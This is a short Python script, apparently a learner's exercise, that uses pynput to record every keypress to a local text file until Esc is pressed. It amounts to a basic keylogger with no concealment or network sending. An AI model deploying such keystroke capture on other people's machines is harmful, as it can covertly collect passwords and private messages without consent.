#Cannot able to write sentences 
from pynput import keyboard

def log_key(key):
    with open("log_key.txt","a")as file:
        try : 
            file.write(f"{key.char}")
        except AttributeError:
            file.write(f"[{key.name}]")
    if key == keyboard.Key.esc : 
        return False 
with keyboard.Listener (on_press=log_key)as listener:
        listener.join();

